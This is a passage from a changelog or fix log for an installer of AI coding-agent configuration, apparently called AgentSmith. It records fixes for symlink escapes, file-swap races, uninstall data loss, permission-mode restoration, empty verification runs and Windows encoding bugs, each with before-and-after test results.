  `{"permissions":{"defaultMode":"acceptEdits"}}`, while it reported that only AgentSmith-owned
  blocks were removed. Uninstall dropped any `acceptEdits` or `bypassPermissions` value and then
  removed the emptied file. Install now records the mode it wrote, the value it replaced, and
  whether it created the file; uninstall restores that value only if the mode is unchanged and never
  deletes a file it did not create. `scripts/test-installer-safety.py` failed before the fix (file
  deleted, earlier mode lost) and passes after.
- [x] 2026-10-26 — GitHub issue #50b: a `.harness` or `.agentsmith` link out of the target was
  refused (exit 2) only after `AGENTS.md` and `CLAUDE.md` were written, and for profiles other than
  `software-dev` it was not refused at all. Adapter files, `docs/`, project and user-level native
  config, runtime files and global rules files had no link check. One preflight now lists every
  destination of the install and refuses before the first write when any of them is, sits under, or
  contains a link (dangling or not) that resolves outside its root. Every low-level writer also
  checks the active roots, and runtime, template and design-system copies replace a linked file
  instead of writing through it. `test-installer-safety.py` (project, runtime-file, dangling,
  contained and global cases) failed before and passes after.
- [x] 2026-10-26 — `agentsmith verify --only <filter>` that matched no phase printed "all 0
  verification phases passed" and exited 0 (reproduced on master `3fd1846`); a `verify.conf` with no
  phases and `--record` did the same, the latter writing a passing receipt for nothing.
  `scripts/verify.sh` also exited 0 on "No matching phases." Both now exit non-zero and name the
  filter. `--list` with an empty result still exits 0 with a warning, because a listing asserts
  nothing. `EmptyVerificationTests` in `test-verify-receipts.py` failed 5 of 5 before and pass
  after.
- [x] 2026-10-26 — Independent review (Codex) of the containment preflight: with `--with-hooks`, a
  `.git/hooks` link out of the repository, or a `core.hooksPath` outside it, still received the
  pre-commit hook, because the hook path was not in the preflight. The preflight now asks Git for
  the hooks folder and refuses one that resolves outside the target or the repository's common Git
  folder (a linked worktree keeps its hooks in the main checkout, which stays allowed). The review's
  reproducer and two new tests failed before and pass after.
- [x] 2026-10-26 — Same review: the preflight listed only the default status-line helper names, but
  the install picks `agentsmith-statusline-1.py` (and so on) when the default name is taken. A link
  at that name out of HOME was refused only by the write guard, after `AGENTS.md`, `CLAUDE.md` and
  `.claude/settings.json` were written. The preflight now asks the status-line code for the exact
  helper files it will write. The reproducer (`rc 2 AGENTS_written True`) now reports
  `AGENTS_written False`; a new test failed before and passes after.
- [x] 2026-10-26 — Found while fixing the status-line preflight: the updater's root translation
  missed paths in JSON written with ASCII escapes (`\u00fc` for `ü`, as Python's default
  `json.dumps` writes). A staged install then saw the live HOME's status-line helper path in the
  shadow state and could write the live helper during `update plan` when its bytes changed. The
  translation now also maps the escaped spelling. `test_legacy_claude_global_foreign_mcp_survives_plan_apply_and_health`
  failed after the preflight change and passes with this fix.
- [x] 2026-10-26 — Same review, two races after the preflight: (1) a `.agentsmith` link to HOME
  created after the preflight let project runtime files land in HOME, because the write guard
  accepted any install root; (2) swapping a folder for a link between the guard and file creation
  wrote about 450 KB of runtime outside the target. The guard now holds each path to the root that
  spells it, and on POSIX every guarded write creates its temporary file with `O_EXCL | O_NOFOLLOW`
  inside a folder opened component by component with `O_NOFOLLOW`, then renames it within that
  folder. Both reproducers and two in-process tests (`RaceTests`) failed before and pass after.
- [ ] 2026-10-26 — Residual race risk after the fix above (local attacker who can swap files during
  an install): on Windows, which has no directory descriptors, guarded writes still check paths and
  then write by path. On every platform, skill directory replacement (`rmtree` and `copytree`) and
  the `chmod` that makes the launcher and the Git hook executable still act by path after the
  check. The preflight and the path guard still refuse anything that is already a link when they
  look.
- [x] 2026-10-26 — Same review: uninstall deleted a user-created `~/.claude/settings.json` holding
  only `{}` when it removed the last AgentSmith hook or status line from it (after
  `install --global --agent claude --with-memory-startup`, or after a project install that added the
  status line). The #50a record covered only the default mode. Install now records which
  configuration files it created (`created_files` in the state beside them: Claude and Codex
  settings and hooks, `.mcp.json`, Gemini settings, Codex `config.toml`); uninstall deletes an
  emptied file only when that record names it and otherwise leaves `{}`. State from earlier
  releases has no record and keeps the old behaviour. Two new tests failed before and pass after.
- [x] 2026-10-26 — Same review: uninstall changed the user's bytes in `AGENTS.md` and `CLAUDE.md`
  outside the managed block (CRLF became LF, leading and trailing whitespace was stripped, a final
  LF was added). Uninstall now works on bytes and removes only the block plus the one line break
  install put on each side of it; install now always adds exactly one line break before an
  appended block, so the removal is exact. The user's text before and after the block, including
  CRLF and edge whitespace, comes back byte for byte. The new test failed before (LF and CRLF) and
  passes after; the public proof's existing-config lifecycle is unchanged.
- [x] 2026-10-26 — Same review: an explicit `"defaultMode": null` became `{}` after install and
  uninstall, because a missing key and a null value were recorded the same way. The record now
  keeps whether the mode and the `permissions` object existed. The new test failed before and
  passes after.
- [x] 2026-10-26 — Same review: a project profile that is a named pipe made `install` hang (the
  read waited for a writer). The profile is now opened with `O_NONBLOCK` and refused unless it is a
  regular file; on Windows the path check requires a regular file before opening. The review's
  reproducer timed out before and now exits 2; a new test failed (hung) before and passes after.
- [x] 2026-10-26 — PR #61 CI run `40317178374` (ubuntu-latest): a legacy global update failed with
  "staged managed changes do not match the authenticated plan". A global plan's target root is HOME
  itself, and on Linux both have one spelling, so root translation held two destinations for the
  same text in a set and picked the shadow target or the shadow HOME at random (the order depends
  on the per-process hash seed). Plan and apply could then disagree, or the status-line helper
  could land in the shadow target. Translation now keeps one destination per spelling, HOME before
  target, in a fixed order. Reproduced in a Linux container before the fix; a new test that runs
  12 hash seeds failed before and passes after.
- [x] 2026-10-26 — PR #61 CI run `40317178374` (windows-latest): `test_git_hook_of_a_linked_worktree_is_allowed`
  found no `pre-commit` in the main checkout after a successful install into a linked worktree.
  Not reproducible here (no Windows host). Reading the code did not show a Windows-only branch
  that skips the hook; Git on macOS and in the Linux container reports normalised absolute paths.
  Hardened anyway: Git's hooks and common-folder answers are now `normpath`-ed (collapses `..`,
  native separators), with a unit test that feeds an unresolved, forward-slash answer. The worktree
  test now prints Git's answer and the installer output when it fails, so the next native run names
  the cause. It did (run `40325409578`): Git answered in UTF-8, but `git_hooks_location()` decoded
  with the Windows locale (CP-1252), so `ü` became `Ã¼` and the hook went into a mis-spelled
  folder. The call now decodes UTF-8 (`surrogateescape`); a test that forces the CP-1252 decoder
  failed before and passes after. Native Windows confirmation of the fix is CI's.

## Copied repository intake (2026-11-14)

### SF-17: a copy of the repository silently applied the contributor agreement (fixed)

2026-11-14 — The tracked root `AGENTS.md` is AgentSmith's own contributor agreement. Codex reads
it directly, and Claude Code reads it when no `CLAUDE.md` exists. Someone who cloned or copied the
repository without the installer got that agreement and was never asked what work they do, and
`status` called the copy `legacy`. Fixed: a hand-written routing note above the managed block sends
anyone who is not developing AgentSmith to `AGENT-INSTALL.md`; `status` reports topology `copied`
for an AgentSmith source tree whose origin is not `PromptPartner/agentsmith` (or that has no
origin); the guide carries the wizard's question list, generated from `WIZARD_QUESTIONS` and
checked by `test-guided-install.py`, and a path for agents without the CLI.

